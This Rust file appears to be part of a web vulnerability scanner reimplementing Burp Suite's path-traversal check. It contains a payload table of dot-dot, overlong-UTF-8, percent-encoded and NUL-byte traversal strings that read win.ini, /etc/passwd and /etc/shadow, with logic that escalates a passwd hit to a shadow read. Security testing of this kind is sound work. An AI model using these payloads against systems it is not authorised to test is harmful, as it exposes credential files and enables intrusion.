// Split from scan.rs (L5, issue #35). Bodies unchanged; visibility promoted
// to pub where siblings across the split need access.

/// burp.Zsv7: audit speed. A payload is used when configured >= payload tier
/// (Zsv7.Zi). Set in Settings > Scanner > Audit speed (`Shared::scan_speed`).
#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug)]
pub enum ScanSpeed {
    Fast,
    Normal,
    Thorough,
}

impl ScanSpeed {
    pub fn from_u8(v: u8) -> Self {
        match v {
            0 => ScanSpeed::Fast,
            2 => ScanSpeed::Thorough,
            _ => ScanSpeed::Normal,
        }
    }
}

pub const OS_WINDOWS: u8 = 0;

pub const OS_UNIX: u8 = 1;

/// burp.Zco6: FILENAME_WINDOWS, FILENAME_PASSWD_UNIX, FILENAME_SHADOW_UNIX.
pub const TRAV_FILENAMES: [&str; 3] = ["win.ini", "passwd", "shadow"];

/// burp.Zw_c.ZE: per-OS file-content markers. Burp stores them upper-cased
/// in byte tries, i.e. the match is ASCII case-insensitive.
pub const FILE_MARKERS: [&[&str]; 2] = [
    &[
        "; FOR 16-BIT APP SUPPORT",
        "[FONTS]",
        "[EXTENSIONS]",
        "[MCI EXTENSIONS]",
        "[FILES]",
    ],
    &["ROOT:", "BIN:", "NOBODY:"],
];

/// burp.Zhcu row: os (Zg), placement (Ze: 0 = replace the value, 1 = value +
/// payload, 2 = payload + NUL + value), tier (ZY), text (ZH). Chars
/// U+0080..U+00FF stand for single raw bytes (Burp encodes with ISO-8859-1).
pub struct TravPayload {
    os: u8,
    placement: u8,
    speed: ScanSpeed,
    text: &'static str,
}

pub const fn tp(os: u8, placement: u8, speed: ScanSpeed, text: &'static str) -> TravPayload {
    TravPayload {
        os,
        placement,
        speed,
        text,
    }
}

/// burp.Zscp.ZL, in Burp's order.
pub const TRAVERSAL_PAYLOADS: &[TravPayload] = {
    use ScanSpeed::*;
    &[
        tp(
            0,
            0,
            Fast,
            "..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
        ),
        tp(0, 0, Normal, "c:\\windows\\win.ini"),
        tp(
            0,
            0,
            Thorough,
            "../../../../../../../../../../../../../../../../windows/win.ini",
        ),
        tp(
            0,
            0,
            Thorough,
            "..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\winnt\\win.ini",
        ),
        tp(
            0,
            0,
            Thorough,
            "../../../../../../../../../../../../../../../../winnt/win.ini",
        ),
        tp(0, 0, Thorough, "\\windows\\win.ini"),
        tp(0, 0, Thorough, "file:///c:/windows/win.ini"),
        tp(
            0,
            0,
            Thorough,
            "...\\.\\...\\.\\...\\.\\...\\.\\...\\.\\...\\.\\...\\.\\...\\.\\...\\.\\...\\.\\windows\\win.ini",
        ),
        tp(
            0,
            0,
            Thorough,
            ".../.\\.../.\\.../.\\.../.\\.../.\\.../.\\.../.\\.../.\\.../.\\.../.\\windows/win.ini",
        ),
        tp(
            0,
            0,
            Thorough,
            "...\\./...\\./...\\./...\\./...\\./...\\./...\\./...\\./...\\./...\\./windows/win.ini",
        ),
        tp(
            0,
            0,
            Thorough,
            "\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{9c}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{9c}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{9c}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{9c}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{9c}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{9c}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{9c}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{9c}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{9c}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{9c}windows\u{c0}\u{9c}win.ini",
        ),
        tp(
            0,
            0,
            Thorough,
            "%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5cwindows%5cwin.ini",
        ),
        tp(
            0,
            1,
            Fast,
            "..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
        ),
        tp(
            0,
            1,
            Thorough,
            "../../../../../../../../../../../../../../../../windows/win.ini",
        ),
        tp(
            0,
            1,
            Thorough,
            "..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\winnt\\win.ini",
        ),
        tp(
            0,
            1,
            Thorough,
            "../../../../../../../../../../../../../../../../winnt/win.ini",
        ),
        tp(
            0,
            2,
            Normal,
            "..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
        ),
        tp(0, 2, Thorough, "c:\\windows\\win.ini"),
        tp(
            0,
            2,
            Thorough,
            "..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\winnt\\win.ini",
        ),
        tp(
            1,
            0,
            Fast,
            "../../../../../../../../../../../../../../../../etc/passwd",
        ),
        tp(1, 0, Normal, "/etc/passwd"),
        tp(1, 0, Thorough, "file:///etc/passwd"),
        tp(
            1,
            0,
            Thorough,
            "..././..././..././..././..././..././..././..././..././..././etc/passwd",
        ),
        tp(
            1,
            0,
            Thorough,
            "\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{af}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{af}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{af}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{af}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{af}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{af}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{af}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{af}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{af}\u{c0}\u{ae}\u{c0}\u{ae}\u{c0}\u{af}etc\u{c0}\u{af}passwd",
        ),
        tp(
            1,
            0,
            Thorough,
            "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        ),
        tp(
            1,
            1,
            Fast,
            "../../../../../../../../../../../../../../../../etc/passwd",
        ),
        tp(
            1,
            2,
            Normal,
            "../../../../../../../../../../../../../../../../etc/passwd",
        ),
    ]
};

/// burp.Zp3a.Zf: the effective tier. THOROUGH when configured so, when the
/// base value is empty, or when it looks like a path (Zp3a.ZJ).
pub fn traversal_speed(configured: ScanSpeed, value: &str) -> ScanSpeed {
    use std::sync::OnceLock;
    static PATHLIKE: OnceLock<regex::Regex> = OnceLock::new();
    if configured == ScanSpeed::Thorough || value.is_empty() {
        return ScanSpeed::Thorough;
    }
    let re = PATHLIKE
        .get_or_init(|| regex::Regex::new(r"^([ -.0-\[\]-~]*[\\/.][ -.0-\[\]-~]+)+$").unwrap());
    if re.is_match(value) {
        ScanSpeed::Thorough
    } else {
        configured
    }
}

/// burp.Zscp.Za: placement-0 payloads, then value + placement-1 payloads,
/// then placement-2 payloads + NUL + value.
pub fn traversal_candidates(value: &str, os: u8, speed: ScanSpeed) -> Vec<String> {
    let pick = |placement: u8| {
        TRAVERSAL_PAYLOADS
            .iter()
            .filter(move |p| p.os == os && p.placement == placement && speed >= p.speed)
            .map(|p| p.text)
    };
    let mut out: Vec<String> = pick(0).map(str::to_string).collect();
    out.extend(pick(1).map(|p| format!("{value}{p}")));
    out.extend(pick(2).map(|p| format!("{p}\u{0}{value}")));
    out
}

/// burp.Zw_c constructor: markers already present in the baseline response
/// are disabled, so a page that always says "[FILES]" never reports.
pub fn file_marker_baseline(baseline: &str, os: u8) -> Vec<bool> {
    let up = baseline.to_ascii_uppercase();
    FILE_MARKERS[os as usize]
        .iter()
        .map(|m| marker_in(&up, os, m))
        .collect()
}

/// burp.Zw_c.ZN: the enabled markers for `os` found in `body`.
pub fn file_marker_hits(body: &str, os: u8, suppressed: &[bool]) -> Vec<&'static str> {
    let up = body.to_ascii_uppercase();
    FILE_MARKERS[os as usize]
        .iter()
        .enumerate()
        .filter(|(i, m)| !suppressed.get(*i).copied().unwrap_or(false) && marker_in(&up, os, m))
        .map(|(_, m)| *m)
        .collect()
}

/// Whether `up`, upper-cased, has the marker: the password file's ones only as
/// the start of an account line.
fn marker_in(up: &str, os: u8, marker: &str) -> bool {
    match os {
        OS_UNIX => account_line(up, marker),
        _ => up.contains(marker),
    }
}

/// Whether `name` (`ROOT:`) begins an account line of a password or shadow
/// file: a field without blanks, then a colon and a number. The bare word is
/// in ordinary text too, such as `_to_root: bool` of a traceback or
/// `/usr/bin:/usr/sbin:` of a search path.
fn account_line(text: &str, name: &str) -> bool {
    text.match_indices(name).any(|(at, _)| {
        let before = &text[..at];
        // A line break written as `\n` by JSON ends a line too.
        let word_before = !before.ends_with("\\N")
            && before
                .chars()
                .next_back()
                .is_some_and(|c| c.is_alphanumeric() || c == '_');
        let rest = &text[at + name.len()..];
        let end = |c: char| c == ':' || c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>');
        let Some(ids) = rest
            .find(end)
            .and_then(|n| rest[n..].strip_prefix(':'))
            .filter(|ids| ids.starts_with(|c: char| c.is_ascii_digit() || c == '-'))
        else {
            return false;
        };
        !word_before || home_follows(ids)
    })
}

/// Whether `ids`, what follows the password field, goes on like a line of a
/// password file: two numbers, a comment and an absolute path. Such a line is
/// one also right behind other text: an entity in `<b>text&x;</b>` puts the
/// file there, and a page may drop its line breaks.
fn home_follows(ids: &str) -> bool {
    let mut fields = ids.splitn(4, ':');
    let mut field = || fields.next().unwrap_or_default();
    let number = |f: &str| !f.is_empty() && f.bytes().all(|b| b.is_ascii_digit());
    let (user, group, _comment, home) = (field(), field(), field(), field());
    number(user) && number(group) && home.starts_with('/')
}

/// burp.Zp3a.Zd/ZG: the negative control. The first known filename in the
/// payload gets an `X` appended (passwd -> passwdX); otherwise `X` is appended.
pub fn traversal_control(payload: &str) -> String {
    match TRAV_FILENAMES.iter().find(|f| payload.contains(*f)) {
        Some(f) => payload.replace(f, &format!("{f}X")),
        None => format!("{payload}X"),
    }
}

/// Encode a payload for a URL query insertion point: chars outside
/// printable ASCII are Burp's ISO-8859-1 bytes, sent percent-encoded, as are
/// the delimiters that would otherwise split the request line or the query.
/// A character that has no such byte (above U+00FF) goes as its UTF-8 bytes.
/// A `%` that begins an escape stays: some payloads are encoded already. Any
/// other is data (`%{7*7}`, `<%= 7*7 %>`), and strict servers drop a
/// parameter with a broken escape, or refuse the request.
pub fn encode_query_payload(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let escape = |rest: &[u8]| match rest {
        // `%uXXXX` of old IIS, and `%%35c`, which decodes twice.
        [b'u' | b'U' | b'%', ..] => true,
        [a, b, ..] => a.is_ascii_hexdigit() && b.is_ascii_hexdigit(),
        _ => false,
    };
    for (at, c) in s.char_indices() {
        let b = c as u32;
        if c == '%' && !escape(&s.as_bytes()[at + 1..]) {
            out.push_str("%25");
            continue;
        }
        if b > 0xff {
            for b in c.encode_utf8(&mut [0; 4]).bytes() {
                out.push_str(&format!("%{b:02X}"));
            }
        } else if b <= 0x20 || b >= 0x7f || matches!(c, '&' | '#') {
            out.push_str(&format!("%{b:02X}"));
        } else {
            out.push(c);
        }
    }
    out
}

/// [`encode_query_payload`] for a query or form body value, where a server
/// reads a bare `+` as a space (#2231).
pub fn encode_form_payload(s: &str) -> String {
    encode_query_payload(s).replace('+', "%2B")
}

/// The answer to a negative control, asked for once more when none came.
/// None is no evidence either way, so the caller drops its candidate.
pub fn control_answer<F: FnMut(&str) -> Option<String>>(
    control: &str,
    send: &mut F,
) -> Option<String> {
    send(control).or_else(|| send(control))
}

pub struct FileReadHit {
    pub payload: String,
    pub file: &'static str,
    pub markers: Vec<&'static str>,
}

/// burp.Zp3a.ZF/ZM/Zg/ZS: try Windows then Unix candidates; a candidate hits
/// when enabled markers appear AND its `X` control shows none (ZV). A Unix
/// passwd hit is escalated to shadow (Zg); the shadow hit wins if it confirms.
/// `send` returns the response body for a raw (unencoded) payload value.
pub fn run_traversal_check<F: FnMut(&str) -> Option<String>>(
    value: &str,
    baseline: &str,
    configured: ScanSpeed,
    mut send: F,
) -> Option<FileReadHit> {
    let speed = traversal_speed(configured, value);
    let probe = |payload: &str, os: u8, send: &mut F| -> Option<Vec<&'static str>> {
        let suppressed = file_marker_baseline(baseline, os);
        let markers = file_marker_hits(&send(payload)?, os, &suppressed);
        if markers.is_empty() {
            return None;
        }
        let control = control_answer(&traversal_control(payload), send)?;
        if !file_marker_hits(&control, os, &suppressed).is_empty() {
            return None; // markers regardless of filename: not a file read
        }
        Some(markers)
    };
    for os in [OS_WINDOWS, OS_UNIX] {
        for cand in traversal_candidates(value, os, speed) {
            let Some(markers) = probe(&cand, os, &mut send) else {
                continue;
            };
            if os == OS_UNIX {
                let shadow = cand.replace("passwd", "shadow");
                if let Some(m2) = probe(&shadow, OS_UNIX, &mut send) {
                    return Some(FileReadHit {
                        payload: shadow,
                        file: "/etc/shadow",
                        markers: m2,
                    });
                }
            }
            let file = if os == OS_WINDOWS {
                "win.ini"
            } else {
                "/etc/passwd"
            };
            return Some(FileReadHit {
                payload: cand,
                file,
                markers,
            });
        }
    }
    None
}
